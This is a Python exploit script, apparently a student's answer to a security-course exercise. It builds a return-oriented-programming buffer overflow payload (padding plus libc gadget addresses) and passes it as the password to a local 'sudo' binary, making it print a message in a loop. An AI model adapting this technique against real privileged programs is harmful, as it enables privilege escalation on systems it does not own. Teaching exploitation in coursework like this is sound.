import os
import sys
import base64
import struct
import addresses
from infosec.core import assemble
from search import GadgetSearch

PATH_TO_SUDO = './sudo'
LIBC_DUMP_PATH = './libc.bin'

def get_string(student_id):
    return ('Take me (%s) to your leader!' % student_id).encode() # Bytes representation


def get_arg() -> bytes:
    """
    This function returns the (pre-encoded) `password` argument to be sent to
    the `sudo` program.

    This data should cause the program to execute our ROP-chain for printing our
    message in an endless loop. Make sure to return a `bytes` object and not an
    `str` object.

    NOTES:
    1. Use `addresses.PUTS` to get the address of the `puts` function.
    2. Don't write addresses of gadgets directly - use the search object to
       find the address of the gadget dynamically.

    WARNINGS:
    0. Don't delete this function or change it's name/parameters - we are going
       to test it directly in our tests, without running the main() function
       below.

    Returns:
         The bytes of the password argument.
    """
    search = GadgetSearch(LIBC_DUMP_PATH)
    offset = 135
    my_string = get_string(111111111)
    pop_ebp = search.find('POP ebp')
    pop_eax = search.find('POP eax') # Skips 4 bytes on the stack
    pop_esp = search.find('POP esp')
    password = b'a'*offset + struct.pack('<IIIIIII', pop_ebp, addresses.PUTS, addresses.PUTS, pop_eax, addresses.MY_STRING, pop_esp, addresses.JUMP_TO)+ my_string 
    return password
    raise NotImplementedError()


def main(argv):
    # WARNING: DON'T EDIT THIS FUNCTION!
    # NOTE: os.execl() accepts `bytes` as well as `str`, so we will use `bytes`.
    os.execl(PATH_TO_SUDO, PATH_TO_SUDO, base64.b64encode(get_arg()))


if __name__ == '__main__':
    main(sys.argv)
